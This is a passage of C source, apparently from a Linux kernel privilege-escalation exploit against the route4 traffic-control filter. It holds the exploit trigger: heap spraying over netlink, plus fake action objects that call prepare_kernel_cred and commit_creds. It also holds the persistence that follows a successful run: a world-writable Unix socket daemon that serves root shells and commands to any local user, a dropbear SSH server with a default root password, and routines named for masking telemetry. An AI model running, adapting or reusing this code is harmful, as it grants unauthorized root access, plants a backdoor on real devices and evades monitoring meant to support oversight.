    char *argv[] = { "dropbear", "-R", "-p", "22", "-P", "/dev/null", NULL };
    int fd, st;
    pid_t pid;

    if (config_password(cfgpw, sizeof(cfgpw)) == 0 && cfgpw[0])
        pw = cfgpw;
    if (!pw || !*pw)
        pw = "useradmin";

    fd = unpack_dropbear();
    if (fd < 0)
        return -1;

    (void)setenv("DROPBEAR_ROOT_PASSWORD", pw, 1);

    pid = fork();
    if (pid == 0) {
        fexecve(fd, argv, environ);
        {
            char path[64];

            snprintf(path, sizeof(path), "/proc/self/fd/%d", fd);
            execve(path, argv, environ);
        }
        _exit(127);
    }
    close(fd);
    if (pid < 0)
        return -1;
    if (waitpid(pid, &st, 0) != pid)
        return -1;
    if (!WIFEXITED(st) || WEXITSTATUS(st) != 0)
        return -1;
    return 0;
}

/* One connection: "SHELL [rows cols]" or "EXEC <command>".  A pty is used
 * when possible so job control and line editing behave like a real su. */
static void rootd_run(int conn)
{
    char line[512];
    char *cmd = NULL;
    int rows = 0, cols = 0;
    int master = -1, slave = -1;
    pid_t pid = -1;

    signal(SIGCHLD, SIG_DFL);
    signal(SIGPIPE, SIG_DFL);
    signal(SIGHUP, SIG_DFL);
    signal(SIGINT, SIG_DFL);
    signal(SIGTERM, SIG_DFL);

    line[0] = '\0';
    if (read_line_fd(conn, line, sizeof(line)) <= 0)
        return;

    if (strcmp(line, "NETFD") == 0) {
        if (daemon_netfd >= 0 && send_fd(conn, daemon_netfd) == 0) {
            pid_t p = getppid();

            if (p > 1)
                (void)kill(p, SIGUSR1);
        }
        return;
    }

    if (strncmp(line, "EXEC ", 5) == 0) {
        cmd = line + 5;
    } else if (strncmp(line, "SHELL", 5) == 0) {
        (void)sscanf(line + 5, "%d %d", &rows, &cols);
    } else {
        cmd = line;             /* tolerate a bare command */
    }

    master = posix_openpt(O_RDWR | O_NOCTTY);
    if (master >= 0 && grantpt(master) == 0 && unlockpt(master) == 0) {
        char *slave_name = ptsname(master);

        if (slave_name)
            slave = open(slave_name, O_RDWR | O_NOCTTY);
    }
    if (master >= 0 && slave >= 0) {
        struct winsize ws;

        if (rows > 0 && cols > 0) {
            memset(&ws, 0, sizeof(ws));
            ws.ws_row = (unsigned short)rows;
            ws.ws_col = (unsigned short)cols;
            (void)ioctl(slave, TIOCSWINSZ, &ws);
        }

        pid = fork();
        if (pid == 0) {
            close(master);
            (void)setsid();
            (void)ioctl(slave, TIOCSCTTY, 0);
            dup2(slave, 0);
            dup2(slave, 1);
            dup2(slave, 2);
            if (slave > 2)
                close(slave);
            if (cmd)
                execl("/bin/sh", "sh", "-c", cmd, (char *)NULL);
            execl("/bin/sh", "sh", "-i", (char *)NULL);
            _exit(127);
        }
        close(slave);
        if (pid > 0) {
            int st = -1;

            proxy_sock_pty(conn, master, pid, &st);
            close(master);
            return;
        }
        close(master);
    } else {
        if (slave >= 0)
            close(slave);
        if (master >= 0)
            close(master);
    }

    /* No pty available: socket as stdio still gives a useful root shell. */
    pid = fork();
    if (pid == 0) {
        (void)setsid();
        dup2(conn, 0);
        dup2(conn, 1);
        dup2(conn, 2);
        if (conn > 2)
            close(conn);
        if (cmd)
            execl("/bin/sh", "sh", "-c", cmd, (char *)NULL);
        execl("/bin/sh", "sh", "-i", (char *)NULL);
        _exit(127);
    }
    if (pid > 0) {
        int st = -1;

        (void)waitpid(pid, &st, 0);
    }
}

static void rootd_serve(void)
{
    struct sockaddr_un sa;
    int s;

    s = socket(AF_UNIX, SOCK_STREAM, 0);
    if (s < 0)
        goto hold;

    memset(&sa, 0, sizeof(sa));
    sa.sun_family = AF_UNIX;
    strncpy(sa.sun_path, ROOTD_SOCK, sizeof(sa.sun_path) - 1);
    unlink(ROOTD_SOCK);
    if (bind(s, (struct sockaddr *)&sa, sizeof(sa)) != 0) {
        close(s);
        goto hold;
    }
    (void)chmod(ROOTD_SOCK, 0666);
    if (listen(s, 8) != 0) {
        close(s);
        goto hold;
    }

    signal(SIGCHLD, SIG_IGN);
    for (;;) {
        int c = accept(s, NULL, NULL);
        pid_t pid;

        if (c < 0) {
            if (errno == EINTR)
                continue;
            usleep(100 * 1000);
            continue;
        }
        pid = fork();
        if (pid == 0) {
            close(s);
            rootd_run(c);
            close(c);
            _exit(0);
        }
        close(c);
    }

hold:
    for (;;)
        pause();
}

#define BUILD_FILE "/var/tmp/rootd.build"

static unsigned long long build_hash(void)
{
    unsigned long long h = 1469598103934665603ULL;
    unsigned char buf[4096];
    int fd = open("/proc/self/exe", O_RDONLY | O_CLOEXEC);
    ssize_t n;

    if (fd < 0)
        return 0;
    while ((n = read(fd, buf, sizeof(buf))) > 0) {
        ssize_t i;

        for (i = 0; i < n; i++) {
            h ^= buf[i];
            h *= 1099511628211ULL;
        }
    }
    close(fd);
    return h;
}

static int build_hash_same(unsigned long long h)
{
    FILE *f = fopen(BUILD_FILE, "r");
    unsigned long long got;

    if (!f)
        return 0;
    if (fscanf(f, "%llx", &got) != 1) {
        fclose(f);
        return 0;
    }
    fclose(f);
    return got == h;
}

static void write_build_hash(unsigned long long h)
{
    FILE *f = fopen(BUILD_FILE, "w");

    if (!f)
        return;
    fprintf(f, "%016llx\n", h);
    fclose(f);
}

/* ---------- namespace holder ---------- */

/*
 * The daemon must keep the exploited netns and IPC namespace alive, but it
 * does not need to keep the whole rootd/dropbear process around.  Move those
 * references into a tiny helper that shares this process's address space
 * (CLONE_VM), so the fake tc_action objects stay mapped, then the old daemon
 * can exit after handing the netns fd to the new one.
 */
struct ns_hold_arg {
    int netfd;
    int ipcfd;
    int readyfd;
};

static int ns_holder(void *arg)
{
    struct ns_hold_arg *a = arg;
    int fd;

    (void)prctl(PR_SET_NAME, "tkns", 0, 0, 0);
    signal(SIGHUP, SIG_IGN);
    signal(SIGINT, SIG_IGN);
    signal(SIGTERM, SIG_IGN);
    signal(SIGPIPE, SIG_IGN);
    for (fd = 3; fd < 1024; fd++) {
        if (fd != a->netfd && fd != a->ipcfd && fd != a->readyfd)
            close(fd);
    }
    (void)write(a->readyfd, "1", 1);
    close(a->readyfd);
    for (;;)
        pause();
    return 0;
}

static int start_ns_holder(int netfd)
{
    struct ns_hold_arg *a;
    void *stack;
    int pfd[2], ipcfd, ok = 0;
    char c = 0;
    pid_t pid;
    struct pollfd p;

    if (daemon_can_exit)
        return 0;
    if (pipe(pfd) != 0)
        return -1;
    a = mmap(NULL, sizeof(*a), PROT_READ | PROT_WRITE,
             MAP_SHARED | MAP_ANONYMOUS, -1, 0);
    stack = mmap(NULL, 64 * 1024, PROT_READ | PROT_WRITE,
                 MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    ipcfd = open("/proc/self/ns/ipc", O_RDONLY | O_CLOEXEC);
    if (a == MAP_FAILED || stack == MAP_FAILED || ipcfd < 0) {
        if (a != MAP_FAILED)
            munmap(a, sizeof(*a));
        if (stack != MAP_FAILED)
            munmap(stack, 64 * 1024);
        if (ipcfd >= 0)
            close(ipcfd);
        close(pfd[0]);
        close(pfd[1]);
        return -1;
    }

    a->netfd = netfd;
    a->ipcfd = ipcfd;
    a->readyfd = pfd[1];

    pid = clone(ns_holder, (char *)stack + 64 * 1024,
                CLONE_VM | SIGCHLD, a);
    close(pfd[1]);
    if (pid < 0) {
        close(pfd[0]);
        close(ipcfd);
        return -1;
    }

    p.fd = pfd[0];
    p.events = POLLIN;
    p.revents = 0;
    if (poll(&p, 1, 3000) > 0 && read(pfd[0], &c, 1) == 1 && c == '1')
        ok = 1;
    close(pfd[0]);
    if (ok) {
        daemon_can_exit = 1;
        return 0;
    }
    return -1;
}

static void daemon_exit_signal(int sig)
{
    (void)sig;
    if (daemon_can_exit)
        _exit(0);
}

/* Replace a daemon without re-exploiting: keep the netns fd received over
 * SCM_RIGHTS, start dropbear/rootd in the new build. */
static int start_daemon_fd(int fd)
{
    pid_t pid;
    int devnull;

    pid = fork();
    if (pid < 0)
        return -1;
    if (pid > 0) {
        (void)waitpid(pid, NULL, 0);
        return 0;
    }

    (void)setsid();
    pid = fork();
    if (pid != 0)
        _exit(pid < 0 ? 1 : 0);

    signal(SIGHUP, SIG_IGN);
    signal(SIGINT, SIG_IGN);
    signal(SIGTERM, SIG_IGN);
    signal(SIGPIPE, SIG_IGN);
    signal(SIGCHLD, SIG_DFL);
    (void)chdir("/");
    umask(0);

    devnull = open("/dev/null", O_RDWR);
    if (devnull >= 0)
        dup2(devnull, 0);

    daemon_netfd = fd;
    write_build_hash(build_hash());

    {
        int initfd = open("/proc/1/ns/net", O_RDONLY | O_CLOEXEC);

        if (initfd >= 0) {
            (void)setns(initfd, CLONE_NEWNET);
            close(initfd);
        }
    }
    if (devnull >= 0) {
        dup2(devnull, 1);
        dup2(devnull, 2);
        if (devnull > 2)
            close(devnull);
    }

    (void)start_ns_holder(daemon_netfd);
    signal(SIGUSR1, daemon_exit_signal);
    kill_name("dropbear");
    telemetry_mask();
    cpu_balance();
    telemetry_watch();
    (void)start_dropbear();
    rootd_serve();
    for (;;)
        pause();
}

/* First run: fork an orphan daemon that owns the exploit.  The parent
 * stays alive only to poll the socket and run the requested session. */
static int start_daemon(void)
{
    pid_t pid;
    int devnull;

    pid = fork();
    if (pid < 0) {
        perror("fork");
        return -1;
    }
    if (pid > 0) {
        (void)waitpid(pid, NULL, 0);
        return 0;
    }

    /* Child: detach, then let the orphan do the exploit. */
    (void)setsid();
    pid = fork();
    if (pid != 0)
        _exit(pid < 0 ? 1 : 0);

    signal(SIGHUP, SIG_IGN);
    signal(SIGINT, SIG_IGN);
    signal(SIGTERM, SIG_IGN);
    signal(SIGPIPE, SIG_IGN);
    signal(SIGCHLD, SIG_DFL);
    (void)chdir("/");
    umask(0);

    devnull = open("/dev/null", O_RDWR);
    if (devnull >= 0)
        dup2(devnull, 0);       /* do not hold the login tty for input */

    {
        int ok;
        int holdfd = open("/proc/self/ns/net", O_RDONLY | O_CLOEXEC);

        if (geteuid() == 0) {
            printf("[*] euid 0, skip exploit\n");
            ok = 0;
        } else {
            ok = run_exploit();
        }

        if (ok == 0)
            printf("[+] got root, serving %s\n", ROOTD_SOCK);
        else
            printf("[-] exploit failed, holding netns\n");

        /* Drop the console after the one-time exploit output. */
        if (devnull >= 0) {
            dup2(devnull, 1);
            dup2(devnull, 2);
            if (devnull > 2)
                close(devnull);
        }

        /* The open nsfs fd is the only reference that keeps the child
         * netns (and its dangling route4_filter) from being torn down. */
        if (ok == 0 && holdfd >= 0) {
            int initfd = open("/proc/1/ns/net", O_RDONLY | O_CLOEXEC);

            if (initfd >= 0) {
                (void)setns(initfd, CLONE_NEWNET);
                close(initfd);
            }
            write_build_hash(build_hash());
            daemon_netfd = holdfd;
            (void)start_ns_holder(daemon_netfd);
            signal(SIGUSR1, daemon_exit_signal);
            kill_name("dropbear");
            telemetry_mask();
            cpu_balance();
            telemetry_watch();
            (void)start_dropbear();
            rootd_serve();
        }

        for (;;)
            pause();
    }
}

static int rootd_connect(int tries)
{
    static const char *paths[] = {
        ROOTD_SOCK,
        "/var/run/rootd.sock",
        "/tmp/rootd.sock",
    };
    size_t i;

    if (tries < 1)
        tries = 1;
    while (tries-- > 0) {
        for (i = 0; i < sizeof(paths) / sizeof(paths[0]); i++) {
            struct sockaddr_un sa;
            int fd = socket(AF_UNIX, SOCK_STREAM, 0);

            if (fd < 0)
                return -1;
            memset(&sa, 0, sizeof(sa));
            sa.sun_family = AF_UNIX;
            strncpy(sa.sun_path, paths[i], sizeof(sa.sun_path) - 1);
            if (connect(fd, (struct sockaddr *)&sa, sizeof(sa)) == 0)
                return fd;
            close(fd);
        }
        if (tries > 0)
            usleep(20 * 1000);
    }
    return -1;
}

static struct termios client_saved_termios;
static int client_tty_raw;

static void client_restore_tty(void)
{
    if (client_tty_raw) {
        (void)tcsetattr(0, TCSANOW, &client_saved_termios);
        client_tty_raw = 0;
    }
}

static void client_on_term(int sig)
{
    client_restore_tty();
    _exit(128 + sig);
}

static void client_setup_tty(void)
{
    struct termios raw;

    if (!isatty(0))
        return;
    if (tcgetattr(0, &client_saved_termios) != 0)
        return;
    raw = client_saved_termios;
    cfmakeraw(&raw);
    if (tcsetattr(0, TCSANOW, &raw) == 0)
        client_tty_raw = 1;

    signal(SIGINT, SIG_IGN);
    signal(SIGQUIT, SIG_IGN);
    signal(SIGTSTP, SIG_IGN);
    signal(SIGTERM, client_on_term);
    signal(SIGHUP, client_on_term);
}

static void proxy_client(int s)
{
    char buf[4096];
    int stdin_open = 1;

    for (;;) {
        struct pollfd pfd[2];
        int r;

        pfd[0].fd = stdin_open ? 0 : -1;
        pfd[0].events = POLLIN;
        pfd[0].revents = 0;
        pfd[1].fd = s;
        pfd[1].events = POLLIN;
        pfd[1].revents = 0;

        r = poll(pfd, 2, -1);
        if (r < 0) {
            if (errno == EINTR)
                continue;
            return;
        }
        if (pfd[0].revents & (POLLIN | POLLHUP | POLLERR)) {
            ssize_t n = read(0, buf, sizeof(buf));

            if (n <= 0) {
                stdin_open = 0;
                shutdown(s, SHUT_WR);
            } else if (write_all_fd(s, buf, (size_t)n) != 0) {
                return;
            }
        }
        if (pfd[1].revents & (POLLIN | POLLHUP | POLLERR)) {
            ssize_t n = read(s, buf, sizeof(buf));

            if (n <= 0)
                return;
            if (write_all_fd(1, buf, (size_t)n) != 0)
                return;
        }
    }
}

/* 0: ran a session; 1: daemon exists but the session failed;
 * -1: no daemon (caller should exploit). */
static int rootd_client(int argc, char **argv, int tries)
{
    char line[1024];
    int s = rootd_connect(tries);

    if (s < 0)
        return -1;

    if (argc == 3) {
        snprintf(line, sizeof(line), "EXEC %s\n", argv[2]);
    } else {
        struct winsize ws;

        if (ioctl(0, TIOCGWINSZ, &ws) == 0 && ws.ws_row && ws.ws_col)
            snprintf(line, sizeof(line), "SHELL %u %u\n",
                     (unsigned int)ws.ws_row, (unsigned int)ws.ws_col);
        else
            snprintf(line, sizeof(line), "SHELL\n");
    }

    if (write_all_fd(s, line, strlen(line)) != 0) {
        close(s);
        return 1;
    }

    if (argc == 1)
        client_setup_tty();
    proxy_client(s);
    client_restore_tty();
    close(s);
    return 0;
}

static int run_exploit(void)
{
    unsigned long prepare, commit;

    pin_cpu(0);
    setup_fake_objects();
    prepare = kallsyms_lookup("prepare_kernel_cred");
    commit = kallsyms_lookup("commit_creds");
    if (!prepare || !commit) {
        prepare = 0x80147a24;
        commit = 0x801476e4;
    }
    ops.act = prepare;
    ops.cleanup = commit;
    printf("[*] prepare=%08lx commit=%08lx\n", prepare, commit);

    if (spray_setup() != 0)
        return -1;

    setup_userns();

    nlfd = socket(AF_NETLINK, SOCK_RAW, NETLINK_ROUTE);
    if (nlfd < 0) {
        perror("netlink socket");
        return -1;
    }

    add_qdisc(nlfd);
    tc_filter(nlfd, RTM_NEWTFILTER, 0, 0, 0, NLM_F_EXCL | NLM_F_CREATE);
    tc_filter(nlfd, RTM_NEWTFILTER, 0x11, 0x12, 0, NLM_F_CREATE);

    /* Freed filter is still linked.  Allocate continuously across both CPUs
     * so the RCU callback's kfree is picked up by one of our messages. */
    spray_run();

    printf("[*] triggering dump\n");
    get_filter(nlfd, 0);
    usleep(50 * 1000);

    return in_init_userns() ? 0 : -1;
}

static void usage(const char *argv0)
{
    fprintf(stderr, "usage: %s [-c command] [--config-pw]\n", argv0);
}

int main(int argc, char **argv)
{
    unsigned long long bh;
    int rc, netfd = -1;

    if (argc == 2 && strcmp(argv[1], "--config-pw") == 0) {
        char pw[128];

        if (config_password(pw, sizeof(pw)) != 0 || !pw[0])
            return 1;
        puts(pw);
        return 0;
    }

    if (argc != 1 && (argc != 3 || strcmp(argv[1], "-c") != 0)) {
        usage(argv[0]);
        return 2;
    }
    setvbuf(stdout, NULL, _IONBF, 0);

    bh = build_hash();

    /* Same build: reuse the existing daemon, do not re-open the exploit.
     * Different build: take its netns fd over the UDS, start a new daemon,
     * and let the old one exit after leaving a tkns holder. */
    if (build_hash_same(bh) || access(BUILD_FILE, F_OK) != 0) {
        rc = rootd_client(argc, argv, 1);
        if (rc == 0)
            return 0;
        if (rc == 1)
            return 1;
    } else if (geteuid() == 0) {
        netfd = rootd_get_netfd();
        if (netfd >= 0) {
            if (start_daemon_fd(netfd) == 0) {
                close(netfd);
                rc = rootd_client(argc, argv, 1500);
                if (rc == 0)
                    return 0;
            } else {
                close(netfd);
            }
        }
    }

    /* No old daemon, no fd handover, or handover failed: normal exploit.
     * An old daemon may still be alive; its netns fd or tkns holder is
     * still held, so leaving it alone cannot trigger the pending double-free. */
    if (start_daemon() != 0)
        return 1;

    rc = rootd_client(argc, argv, 1500);
    if (rc == 0)
        return 0;

    fprintf(stderr, "exp: rootd did not appear on %s\n", ROOTD_SOCK);
    return 1;
}
